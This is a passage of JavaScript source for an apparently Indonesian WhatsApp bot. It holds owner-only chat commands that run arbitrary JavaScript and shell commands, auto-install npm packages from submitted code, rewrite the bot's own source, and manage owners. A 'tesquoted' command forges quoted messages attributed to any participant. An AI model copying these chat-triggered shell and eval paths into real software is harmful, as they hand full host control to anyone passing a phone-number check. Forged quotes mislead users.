        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇꜱᴀɴ ʙʀᴏᴀᴅᴄᴀꜱᴛ.', msg)
        await reply(sock, jid, `> ⬣ ʙʀᴏᴀᴅᴄᴀꜱᴛ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ :\n\n${text}`, msg)
        await reactDone()
        break
      }

      //---------------------[ OWNER ] -----------------------\\

      case 'owner': {
        const ownerNum = config.ownerNumber[0]
        let dynamicHeaderOwner = null
        try {
          const mediaObjOwner = await prepareWAMessageMedia(
            { image: { url: config.menuImage } },
            { upload: sock.waUploadToServer }
          )
          if (mediaObjOwner && mediaObjOwner.imageMessage) {
            dynamicHeaderOwner = { title: '', subtitle: '', hasMediaAttachment: true, imageMessage: mediaObjOwner.imageMessage }
          }
        } catch (e) {}

        const interactiveOwner = {
          body: { text: `${headerTitle}${userInfo}ꜱɪʟᴀᴋᴀɴ ʜᴜʙᴜɴɢɪ ᴏᴡɴᴇʀ ᴍᴇʟᴀʟᴜɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ɪɴɪ.` },
          footer: { text: `✦ ${config.botName}` },
          ...(dynamicHeaderOwner ? { header: dynamicHeaderOwner } : {}),
          nativeFlowMessage: {
            buttons: [
              {
                name: 'cta_url',
                buttonParamsJson: JSON.stringify({
                  display_text: '𝗖𝗛𝗔𝗧 𝗢𝗪𝗡𝗘𝗥',
                  url: `https://wa.me/${ownerNum}`,
                  merchant_url: `https://wa.me/${ownerNum}`
                })
              },
              {
                name: 'cta_call',
                buttonParamsJson: JSON.stringify({ display_text: '𝗧𝗘𝗟𝗘𝗣𝗢𝗡 𝗢𝗪𝗡𝗘𝗥', phone_number: ownerNum })
              }
            ]
          }
        }

        const msgOwner = generateWAMessageFromContent(jid, {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: interactiveOwner
            }
          }
        }, { quoted: fakeEventCombo, userJid: sock.user.jid })

        await sock.relayMessage(jid, msgOwner.message, { messageId: msgOwner.key.id })
        await reactDone()
        break
      }

      //---------------------[ EVAL ] -----------------------\\

      case 'eval': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const quotedMsg = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedText = quotedMsg
          ? (quotedMsg.conversation || quotedMsg.extendedTextMessage?.text || quotedMsg.imageMessage?.caption || quotedMsg.videoMessage?.caption || '')
          : ''
        const code = text || quotedText
        if (!code) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴋᴏᴅᴇ ᴊꜱ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʙᴇʀɪꜱɪ ᴋᴏᴅᴇ.', msg)
        try {
          let result = await eval(`(async () => { ${code.includes('return') ? code : `return ${code}`} })()`)
          if (typeof result !== 'string') result = util.inspect(result, { depth: 1 })
          if (result.length > 2000) result = result.slice(0, 2000) + '\n... (ᴛᴇʀᴘᴏᴛᴏɴɢ)'
          await reply(sock, jid, `> 乂 *ᴇᴠᴀʟ*\n\n\`\`\`javascript\n${result}\n\`\`\``, msg)
        } catch (err) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ*\n\n\`\`\`javascript\n${err.message}\n\`\`\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ EXEC ] -----------------------\\

      case 'exec': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ ꜱʜᴇʟʟ.', msg)
        const { exec } = await import('child_process')
        exec(text, { timeout: 15000, maxBuffer: 1024 * 1024 }, async (err, stdout, stderr) => {
          let output = err ? (stderr || err.message) : stdout
          if (!output) output = '(ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴏᴜᴛᴘᴜᴛ)'
          if (output.length > 2000) output = output.slice(0, 2000) + '\n... (ᴛᴇʀᴘᴏᴛᴏɴɢ)'
          await reply(sock, jid, `> 乂 *ᴇxᴇᴄ*\n\n\`\`\`bash\n${output}\n\`\`\``, msg)
        })
        await reactDone()
        break
      }

    //---------------------[ TESFUNC ] -----------------------\\

    case 'tesfunc': {
        if (!isOwnerMsg) return reply(sock, jid, config.errorMsg, msg)

        // Sumber kode tesfunc: utamakan pesan yang di-reply, lalu teks setelah command.
        // Sebelumnya semua parser memakai `q`, tetapi `q` tidak pernah dideklarasikan.
        const _tesfuncMessage = unwrapMessageContent(msg.message) || {}
        const _tesfuncContext = Object.values(_tesfuncMessage)
          .map(value => value?.contextInfo)
          .find(context => context?.quotedMessage) || null
        const _tesfuncQuotedMessage = _tesfuncContext?.quotedMessage || null
        const _tesfuncQuotedText = _tesfuncQuotedMessage
          ? getMessageText({ message: _tesfuncQuotedMessage })
          : ''
        const q = String(_tesfuncQuotedText || text || '')
          .replace(/^\s*```(?:javascript|js|typescript|ts)?\s*/i, '')
          .replace(/```\s*$/i, '')
          .trim()

        if (!q) {
          const tesfuncHelp = new Button(sock)
          tesfuncHelp.setTitle('🧪 𝘁𝗲𝘀𝗳𝘂𝗻𝗰')
          tesfuncHelp.setBody('ᴋɪʀɪᴍ ᴋᴏᴅᴇ ꜱᴇᴛᴇʟᴀʜ ᴄᴏᴍᴍᴀɴᴅ ᴀᴛᴀᴜ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ʏᴀɴɢ ʙᴇʀɪꜱɪ ᴋᴏᴅᴇ ᴊᴀᴠᴀꜱᴄʀɪᴘᴛ/ᴛʏᴘᴇꜱᴄʀɪᴘᴛ.')
          tesfuncHelp.setFooter(`ᴄᴀʀᴀ ᴘᴀᴋᴀɪ:
• ${prefix}ᴛᴇꜱꜰᴜɴᴄ ʀᴇᴛᴜʀɴ 1 + 1
• ʀᴇᴘʟʏ ᴄᴏᴅᴇ ʙʟᴏᴄᴋ ʟᴀʟᴜ ᴋᴇᴛɪᴋ ${prefix}ᴛᴇꜱꜰᴜɴᴄ

ɪᴍᴘᴏʀᴛ ꜱᴛᴀᴛɪꜱ, ʀᴇǫᴜɪʀᴇ(), ᴅᴀɴ ᴅʏɴᴀᴍɪᴄ ɪᴍᴘᴏʀᴛ ᴀᴋᴀɴ ᴅɪᴀᴜᴅɪᴛ ꜱᴇʙᴇʟᴜᴍ ᴇᴋꜱᴇᴋᴜꜱɪ.`)
          tesfuncHelp.addReply('⌂ 𝗼𝘄𝗻𝗲𝗿 𝗺𝗲𝗻𝘂', `${prefix}ownermenu`)
          await tesfuncHelp.send(jid, { quoted: msg })
          await reactDone()
          break
        }

        const builtins = new Set(builtinModules)
        const packageJsonPath = path.resolve('./package.json')
        const pkgData = JSON.parse(readFileSync(packageJsonPath, 'utf-8'))
        const currentDependencies = Object.keys(pkgData.dependencies || {})

        const importRegex = /import\s+(?:(?:[\w*\s{},]*)\s+from\s+)?['"]([^'"]+)['"]/g
        const requireRegex = /require\(['"]([^'"]+)['"]\)/g
        const dynamicImportRegex = /import\(['"]([^'"]+)['"]\)/g

        const foundModules = new Set()
        let match

        while ((match = importRegex.exec(q)) !== null) foundModules.add(match[1])
        while ((match = requireRegex.exec(q)) !== null) foundModules.add(match[1])
        while ((match = dynamicImportRegex.exec(q)) !== null) foundModules.add(match[1])

        const modulesToInstall = []

        for (let mod of foundModules) {
            const baseMod = mod.startsWith('@') ? mod.split('/').slice(0, 2).join('/') : mod.split('/')[0]
            if (!builtins.has(baseMod) && !baseMod.startsWith('.') && !currentDependencies.includes(baseMod)) {
                modulesToInstall.push(baseMod)
            }
        }

        if (modulesToInstall.length > 0) {
            await reply(sock, jid, `> ⚙️ ᴍᴇɴɢᴜɴᴅᴜʜ ᴍᴏᴅᴜʟ: ${modulesToInstall.join(', ')}\n> ꜱɪꜱᴛᴇᴍ ᴀᴋᴀɴ ᴀᴜᴛᴏ-ʀᴇꜱᴛᴀʀᴛ.`, msg)
            try {
                execSync(`npm install ${modulesToInstall.join(' ')}`, { stdio: 'inherit' })
                utimesSync('./index.js', new Date(), new Date())
                process.exit(0)
            } catch (error) {
                return reply(sock, jid, `> ❌ ɪɴꜱᴛᴀʟᴀꜱɪ ɢᴀɢᴀʟ:\n\n${error.message}`, msg)
            }
        }

        const uniqueId = Date.now() + "_" + Math.floor(Math.random() * 1000000)
        const tempFileName = `tesfunc_eval_${uniqueId}.js`
        const tempFilePath = path.resolve(`./${tempFileName}`)
        const fileUrl = pathToFileURL(tempFilePath).href + `?v=${uniqueId}`

        const importsMatch = q.match(/import\s+[\s\S]*?from\s+['"][^'"]+['"];?|import\s+['"][^'"]+['"];?/g) || []
        const codeWithoutImports = q.replace(/import\s+[\s\S]*?from\s+['"][^'"]+['"];?|import\s+['"][^'"]+['"];?/g, '')

        const wrappedExecutionCode = `
${importsMatch.join('\n')}

export default async function __runDynamic(sock, msg, q, jid, _rawReply, config, sender, args, text, sendImage, sendVideo, sendAudio) {
    const reply = (t, quoted) => _rawReply(sock, jid, t, quoted || msg)
    try {
        ${codeWithoutImports}
    } catch (e) {
        throw e
    }
}
`
        try {
            writeFileSync(tempFilePath, wrappedExecutionCode)
            const { default: executeDynamicCode } = await import(fileUrl)

            const startTime = Date.now()
            const executionResult = await executeDynamicCode(sock, msg, q, jid, reply, config, sender, args, text, sendImage, sendVideo, sendAudio)
            const endTime = Date.now() - startTime

            let formattedOutput = executionResult
            if (typeof executionResult === 'object') {
                formattedOutput = JSON.stringify(executionResult, null, 2)
            }

            await reply(sock, jid, `> ⬣ *ᴛᴇꜱꜰᴜɴᴄ ᴇxᴇᴄᴜᴛɪᴏɴ ꜱᴜᴄᴄᴇꜱꜱ*\n\n> ⏱️ ʟᴀᴛᴇɴᴄʏ: ${endTime}ᴍꜱ\n\n\`\`\`javascript\n${formattedOutput !== undefined ? formattedOutput : 'ᴇᴋꜱᴇᴋᴜꜱɪ ʙᴇʀʜᴀꜱɪʟ ᴛᴀɴᴘᴀ ʀᴇᴛᴜʀɴ ᴠᴀʟᴜᴇ'}\n\`\`\``, msg)
        } catch (executionError) {
            await reply(sock, jid, `> ⬣ *ᴛᴇꜱꜰᴜɴᴄ ᴇxᴇᴄᴜᴛɪᴏɴ ᴇʀʀᴏʀ*\n\n\`\`\`javascript\n${executionError.stack || executionError.message || executionError}\n\`\`\``, msg)
        } finally {
            try {
                unlinkSync(tempFilePath)
            } catch (cleanupError) {}
        }
        await reactDone()
        break
    }

    //---------------------[ TESQUOTED ] -----------------------\\

    case 'tesquoted': {
        if (!isOwnerMsg) return reply(sock, jid, config.errorMsg, msg)


        const _quotedTesquoted = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const _quotedTextTesquoted = _quotedTesquoted
            ? (_quotedTesquoted.conversation || _quotedTesquoted.extendedTextMessage?.text || _quotedTesquoted.imageMessage?.caption || _quotedTesquoted.videoMessage?.caption || '')
            : ''
        const qTesquoted = _quotedTextTesquoted || text

        if (!qTesquoted) return reply(sock, jid, '> ❌ ʀᴇᴘʟʏ ᴋᴏᴅᴇ ᴏʙᴊᴇᴄᴛ ǫᴜᴏᴛᴇᴅ ᴅᴜʟᴜ ʙᴀʀᴜ ᴋᴇᴛɪᴋ `.tesquoted`', msg)

        let parsedQuoted
        try {

            const _strippedQ = qTesquoted.replace(/^\s*(?:const|let|var)\s+\w+\s*=\s*/, '').replace(/;\s*$/, '')
            parsedQuoted = await (async () => { return eval(`(${_strippedQ})`) })()
        } catch (e) {
            return reply(sock, jid, '> ❌ *ᴘᴀʀꜱᴇ ᴇʀʀᴏʀ*\n\n```\n' + e.message + '\n```', msg)
        }

        if (!parsedQuoted?.message || !parsedQuoted?.key) {
            return reply(sock, jid, '> ❌ ᴏʙᴊᴇᴄᴛ ʜᴀʀᴜꜱ ᴘᴜɴʏᴀ ꜰɪᴇʟᴅ `key` ᴅᴀɴ `message`', msg)
        }

        await sock.sendMessage(jid, {
            text: `> 🗂️ *ᴛᴇꜱǫᴜᴏᴛᴇᴅ ꜱᴜᴄᴄᴇꜱꜱ*\n> ⬡ ǫᴜᴏᴛᴇᴅ ᴏʙᴊᴇᴄᴛ ᴅɪᴋɪʀɪᴍ ᴋᴇ ᴄʜᴀᴛ`,
            contextInfo: {
                quotedMessage: parsedQuoted.message,
                participant: parsedQuoted.key.participant || parsedQuoted.key.remoteJid,
                stanzaId: parsedQuoted.key.id
            }
        }, { quoted: msg })
        break
    }

      //---------------------[ ADDCASE ] -----------------------\\

      case 'addcase': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const _quotedAdd = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const _quotedTextAdd = _quotedAdd
          ? (_quotedAdd.conversation || _quotedAdd.extendedTextMessage?.text || _quotedAdd.imageMessage?.caption || _quotedAdd.videoMessage?.caption || '')
          : ''
        const _codeAdd = _quotedTextAdd || text

        if (!_codeAdd) return reply(sock, jid, `> ⬣ ᴛᴇᴍᴘᴇʟ/ʀᴇᴘʟʏ ᴋᴏᴅᴇ \`case 'nama': { ... break }\` ʟᴀʟᴜ ᴋᴇᴛɪᴋ \`${prefix}addcase\`.`, msg)

        const _matchAdd = _codeAdd.match(/case\s*['"`]?([a-zA-Z0-9_]+)['"`]?\s*:/)
        if (!_matchAdd) return reply(sock, jid, `> ⬣ ᴛɪᴅᴀᴋ ᴋᴇᴛᴇᴍᴜ ɴᴀᴍᴀ ᴄᴀꜱᴇ. ᴄᴏɴᴛᴏʜ: \`case 'join2': { ... break }\``, msg)
        const _nameAdd = _matchAdd[1].toLowerCase()

        try {
          const _selfAdd = new URL(import.meta.url).pathname
          let _dataAdd = await fsp.readFile(_selfAdd, 'utf8')
          const _existAdd = new RegExp(`case\\s+['"\`]${_nameAdd}['"\`]\\s*:`, 'i').test(_dataAdd)
          if (_existAdd) return reply(sock, jid, `> ⬣ ᴄᴀꜱᴇ \`${_nameAdd}\` ꜱᴜᴅᴀʜ ᴀᴅᴀ. ɢᴜɴᴀᴋᴀɴ \`${prefix}updatecase\` ᴜɴᴛᴜᴋ ᴜᴘᴅᴀᴛᴇ.`, msg)

          const _posAdd = _dataAdd.lastIndexOf('            default:')
          if (_posAdd === -1) return reply(sock, jid, `> ⬣ ɢᴀ ᴋᴇᴛᴇᴍᴜ ᴘᴏꜱɪꜱɪ ᴅᴇꜰᴀᴜʟᴛ: ᴅɪ ꜰɪʟᴇ.`, msg)

          const _insertAdd = `\n      ${_codeAdd.trim()}\n\n`
          _dataAdd = _dataAdd.slice(0, _posAdd) + _insertAdd + _dataAdd.slice(_posAdd)
          await fsp.writeFile(_selfAdd, _dataAdd, 'utf8')

          await reply(sock, jid, `> 乂 *ᴀᴅᴅ ᴄᴀꜱᴇ*\n\n╭─[ ✦ *ᴄᴀꜱᴇ* ]\n│ ⬡ ɴᴀᴍᴀ : \`${_nameAdd}\`\n│ ⬡ ᴀᴋꜱᴇꜱ : \`${prefix}${_nameAdd}\`\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴅɪᴛᴀᴍʙᴀʜᴋᴀɴ ✅\`\n╰─⬣\n\n> ⌁ ᴀᴋᴛɪꜰ ꜱᴇᴛᴇʟᴀʜ ʀᴇꜱᴛᴀʀᴛ.`, msg)
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ᴀᴅᴅᴄᴀꜱᴇ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ UPDATECASE ] -----------------------\\

      case 'updatecase': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const _quotedUpd = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const _quotedTextUpd = _quotedUpd
          ? (_quotedUpd.conversation || _quotedUpd.extendedTextMessage?.text || _quotedUpd.imageMessage?.caption || _quotedUpd.videoMessage?.caption || '')
          : ''
        const _codeUpd = _quotedTextUpd || text

        if (!_codeUpd) return reply(sock, jid, `> ⬣ ʀᴇᴘʟʏ ᴘᴇꜱᴀɴ ᴋᴏᴅᴇ \`case 'nama': { ... break }\` ʟᴀʟᴜ ᴋᴇᴛɪᴋ \`${prefix}updatecase\`.`, msg)

        const _matchUpd = _codeUpd.match(/case\s*['"`]?([a-zA-Z0-9_]+)['"`]?\s*:/)
        if (!_matchUpd) return reply(sock, jid, `> ⬣ ᴛɪᴅᴀᴋ ᴋᴇᴛᴇᴍᴜ ɴᴀᴍᴀ ᴄᴀꜱᴇ. ᴄᴏɴᴛᴏʜ: \`case 'join2': { ... break }\``, msg)
        const _nameUpd = _matchUpd[1].toLowerCase()

        try {
          const _selfUpd = new URL(import.meta.url).pathname
          let _dataUpd = await fsp.readFile(_selfUpd, 'utf8')
          const _regexUpd = new RegExp(`(\\s*)case\\s+['"\`]${_nameUpd}['"\`]\\s*:[\\s\\S]*?break\\s*\\}`, 'i')
          if (!_regexUpd.test(_dataUpd)) return reply(sock, jid, `> ⬣ ᴄᴀꜱᴇ \`${_nameUpd}\` ʙᴇʟᴜᴍ ᴀᴅᴀ. ɢᴜɴᴀᴋᴀɴ \`${prefix}addcase\` ᴜɴᴛᴜᴋ ᴛᴀᴍʙᴀʜ ʙᴀʀᴜ.`, msg)

          _dataUpd = _dataUpd.replace(_regexUpd, `\n      ${_codeUpd.trim()}`)
          await fsp.writeFile(_selfUpd, _dataUpd, 'utf8')

          await reply(sock, jid, `> 乂 *ᴜᴘᴅᴀᴛᴇ ᴄᴀꜱᴇ*\n\n╭─[ ✦ *ᴄᴀꜱᴇ* ]\n│ ⬡ ɴᴀᴍᴀ : \`${_nameUpd}\`\n│ ⬡ ᴀᴋꜱᴇꜱ : \`${prefix}${_nameUpd}\`\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`ᴅɪᴜᴘᴅᴀᴛᴇ ✅\`\n╰─⬣\n\n> ⌁ ᴀᴋᴛɪꜰ ꜱᴇᴛᴇʟᴀʜ ʀᴇꜱᴛᴀʀᴛ.`, msg)
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ᴜᴘᴅᴀᴛᴇᴄᴀꜱᴇ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ DELCASE ] -----------------------\\

      case 'delcase': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _nameDel = (text || '').trim().toLowerCase()
        if (!_nameDel) return reply(sock, jid, `> ⬣ ᴄᴏɴᴛᴏʜ: \`${prefix}delcase join2\``, msg)

        try {
          const _selfDel = new URL(import.meta.url).pathname
          let _dataDel = await fsp.readFile(_selfDel, 'utf8')
          const _regexDel = new RegExp(`\\s*case\\s+['"\`]${_nameDel}['"\`]\\s*:[\\s\\S]*?break\\s*\\}`, 'i')
          if (!_regexDel.test(_dataDel)) return reply(sock, jid, `> ⬣ ᴄᴀꜱᴇ \`${_nameDel}\` ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.`, msg)

          _dataDel = _dataDel.replace(_regexDel, '')
          await fsp.writeFile(_selfDel, _dataDel, 'utf8')

          await reply(sock, jid, `> ✅ ᴄᴀꜱᴇ \`${_nameDel}\` ʙᴇʀʜᴀꜱɪʟ ᴅɪʜᴀᴘᴜꜱ.\n> ⌁ ᴀᴋᴛɪꜰ ꜱᴇᴛᴇʟᴀʜ ʀᴇꜱᴛᴀʀᴛ.`, msg)
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ᴅᴇʟᴄᴀꜱᴇ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ GETCASE ] -----------------------\\

      case 'getcase': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const _nameGet = (text || '').trim().toLowerCase()
        if (!_nameGet) return reply(sock, jid, `> ⬣ ᴄᴏɴᴛᴏʜ: \`${prefix}getcase join2\``, msg)

        try {
          const _selfGet = new URL(import.meta.url).pathname
          const _dataGet = await fsp.readFile(_selfGet, 'utf8')
          const _regexGet = new RegExp(`case\\s+['"\`]${_nameGet}['"\`]\\s*:[\\s\\S]*?break\\s*\\}`, 'i')
          const _mGet = _dataGet.match(_regexGet)
          if (!_mGet) return reply(sock, jid, `> ⬣ ᴄᴀꜱᴇ \`${_nameGet}\` ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.`, msg)

          await reply(sock, jid, `> 乂 *ɢᴇᴛ ᴄᴀꜱᴇ — \`${_nameGet}\`*\n\n\`\`\`javascript\n${_mGet[0].trim()}\n\`\`\``, msg)
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ɢᴇᴛᴄᴀꜱᴇ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ LISTCASE ] -----------------------\\

      case 'listcase': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        try {
          const _selfList = new URL(import.meta.url).pathname
          const _dataList = await fsp.readFile(_selfList, 'utf8')
          const _allMatches = [..._dataList.matchAll(/case\s+['"`]([a-zA-Z0-9_]+)['"`]\s*:/gi)]
          const _allNames = [...new Set(_allMatches.map(m => m[1].toLowerCase()))].sort()

          const page = Math.max(1, parseInt(text) || 1)
          const perPage = 20
          const totalPages = Math.ceil(_allNames.length / perPage)
          const slice = _allNames.slice((page - 1) * perPage, page * perPage)
          const lines = slice.map(n => `│ ⬡ \`${prefix}${n}\``).join('\n')
          await reply(sock, jid, `╭─[ 🧩 *ᴄᴀꜱᴇ ʟɪꜱᴛ (${page}/${totalPages})* ]\n${lines}\n╰─⬣\n\n> ⌁ ʜᴀʟᴀᴍᴀɴ ʟᴀɪɴ: \`${prefix}listcase 2\``, msg)
          await reactDone()
        } catch (e) {
          await reply(sock, jid, `> ⬣ *ᴇʀʀᴏʀ ʟɪꜱᴛᴄᴀꜱᴇ*\n\`\`\`\n${e.message}\n\`\`\``, msg)
        }
        break
      }

      //---------------------[ ONLYDAFTAR ] -----------------------\\

      case 'onlydaftar': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argDaftar = (text || '').trim().toLowerCase()
        if (argDaftar === 'on') {
          setOnlyDaftar(true)
          await reply(sock, jid, '> ✅ ᴏɴʟʏᴅᴀꜰᴛᴀʀ ꜱᴜᴅᴀʜ `ᴅɪᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else if (argDaftar === 'off') {
          setOnlyDaftar(false)
          await reply(sock, jid, '> ❌ ᴏɴʟʏᴅᴀꜰᴛᴀʀ ꜱᴜᴅᴀʜ `ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else {
          const statusDaftar = isOnlyDaftarEnabled() ? 'ᴀᴋᴛɪꜰ ✅' : 'ɴᴏɴᴀᴋᴛɪꜰ ❌'
          const interactiveOnlyDaftar = {
            body: { text: `> 乂 *𝗢𝗡𝗟𝗬𝗗𝗔𝗙𝗧𝗔𝗥*\n\n╭─[ ✦ *ꜱᴛᴀᴛᴜꜱ* ]\n│ ⬡ ꜱᴛᴀᴛᴜꜱ : \`${statusDaftar}\`\n╰─⬣\n\nᴘɪʟɪʜ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ ᴜɴᴛᴜᴋ ᴍᴇɴɢᴜʙᴀʜ.` },
            footer: { text: config.botName },
            nativeFlowMessage: {
              buttons: [
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '✅ NYALAKAN', id: `${prefix}onlydaftar on` }) },
                { name: 'quick_reply', buttonParamsJson: JSON.stringify({ display_text: '❌ MATIKAN', id: `${prefix}onlydaftar off` }) }
              ]
            }
          }
          const msgOnlyDaftar = generateWAMessageFromContent(jid, {
            viewOnceMessage: {
              message: {
                messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                interactiveMessage: interactiveOnlyDaftar
              }
            }
          }, { quoted: fakeEventCombo, userJid: sock.user.jid })
          await sock.relayMessage(jid, msgOnlyDaftar.message, { messageId: msgOnlyDaftar.key.id })
          await reactDone()
        }
        break
      }

      // ── OWNER MANAGEMENT ──

      //---------------------[ ADDOWNER ] -----------------------\\

      case 'addowner': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const targetFromMessage = await getTargetJid(sock, msg)
        const targetRaw = targetFromMessage || (text || '').trim()
        const normalizedTarget = targetFromMessage ? await normalizeLid(sock, targetFromMessage) : targetRaw
        const numAddOwner = normalizePhoneNumber(normalizedTarget)

        if (!/^\d{7,15}$/.test(numAddOwner)) {
          return reply(sock, jid, `ᴄᴀʀᴀ ᴘᴀᴋᴀɪ: \`${prefix}addowner @tag / reply / nomor\``, msg)
        }

        const resAddOwner = addOwner(numAddOwner)
        if (!resAddOwner.ok) {
          const reason = resAddOwner.reason === 'main'
            ? 'ɴᴏᴍᴏʀ ᴛᴇʀꜱᴇʙᴜᴛ ᴀᴅᴀʟᴀʜ ᴍᴀɪɴ ᴏᴡɴᴇʀ.'
            : resAddOwner.reason === 'exists'
              ? 'ɴᴏᴍᴏʀ ᴛᴇʀꜱᴇʙᴜᴛ ꜱᴜᴅᴀʜ ᴍᴇɴᴊᴀᴅɪ ᴏᴡɴᴇʀ.'
              : 'ɴᴏᴍᴏʀ ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ.'
          return reply(sock, jid, reason, msg)
        }

        config.ownerNumber = getAllOwners()
        await reply(sock, jid, `${resAddOwner.number} ʙᴇʀʜᴀꜱɪʟ ᴅɪᴛᴀᴍʙᴀʜᴋᴀɴ ꜱᴇʙᴀɢᴀɪ ᴏᴡɴᴇʀ.`, msg)
        await reactDone()
        break
      }

      //---------------------[ DELOWNER ] -----------------------\\

      case 'delowner': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

        const targetFromMessage = await getTargetJid(sock, msg)
        const targetRaw = targetFromMessage || (text || '').trim()
        const normalizedTarget = targetFromMessage ? await normalizeLid(sock, targetFromMessage) : targetRaw
        const numDelOwner = normalizePhoneNumber(normalizedTarget)

        if (!/^\d{7,15}$/.test(numDelOwner)) {
          return reply(sock, jid, `ᴄᴀʀᴀ ᴘᴀᴋᴀɪ: \`${prefix}delowner @tag / reply / nomor\``, msg)
        }

        const resDelOwner = delOwner(numDelOwner)
        if (!resDelOwner.ok) {
          const reason = resDelOwner.reason === 'main'
            ? 'ᴍᴀɪɴ ᴏᴡɴᴇʀ ᴛɪᴅᴀᴋ ᴅᴀᴘᴀᴛ ᴅɪʜᴀᴘᴜꜱ.'
            : resDelOwner.reason === 'notfound'
              ? 'ɴᴏᴍᴏʀ ᴛᴇʀꜱᴇʙᴜᴛ ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴘᴀᴅᴀ ᴅᴀꜰᴛᴀʀ ᴏᴡɴᴇʀ ᴛᴀᴍʙᴀʜᴀɴ.'
              : 'ɴᴏᴍᴏʀ ᴛᴀʀɢᴇᴛ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ.'
          return reply(sock, jid, reason, msg)
        }

        config.ownerNumber = getAllOwners()
        await reply(sock, jid, `${resDelOwner.number} ʙᴇʀʜᴀꜱɪʟ ᴅɪʜᴀᴘᴜꜱ ᴅᴀʀɪ ᴅᴀꜰᴛᴀʀ ᴏᴡɴᴇʀ.`, msg)
        await reactDone()
        break
      }

      //---------------------[ LISTOWNER ] -----------------------\\

      case 'listowner': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const allOwners = listOwners()
        const mainOwners = getMainOwners()
        let listOwnerText = `> 乂 *ʟɪꜱᴛ ᴏᴡɴᴇʀ*\n\n╭─[ 👑 *ᴏᴡɴᴇʀ* ]\n`
        allOwners.forEach((num, i) => {
          listOwnerText += `│ ⬡ ${i+1}. @${num}\n`
        })
        listOwnerText += `╰─⬣\n\n> ⬡ ᴛᴏᴛᴀʟ: \`${allOwners.length} ᴏᴡɴᴇʀ\``
        await sock.sendMessage(jid, {
          text: listOwnerText,
          mentions: allOwners.map(n => n + '@s.whatsapp.net')
        }, { quoted: msg })
        await reactDone()
        break
      }

      // ── LIMIT SYSTEM ──

      //---------------------[ LIMIT ] -----------------------\\

      case 'limit': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
        const argLimit = (text || '').trim().toLowerCase()
        if (argLimit === 'on') {
          setLimitEnabled(true)
          await reply(sock, jid, '> ✅ ꜱɪꜱᴛᴇᴍ ʟɪᴍɪᴛ ꜱᴜᴅᴀʜ `ᴅɪᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else if (argLimit === 'off') {
          setLimitEnabled(false)
          await reply(sock, jid, '> ❌ ꜱɪꜱᴛᴇᴍ ʟɪᴍɪᴛ ꜱᴜᴅᴀʜ `ᴅɪɴᴏɴᴀᴋᴛɪꜰᴋᴀɴ`', msg)
        } else {
          const statusLimit = isLimitEnabled() ? 'ᴀᴋᴛɪꜰ ✅' : 'ɴᴏɴᴀᴋᴛɪꜰ ❌'
          const interactiveLimit = {
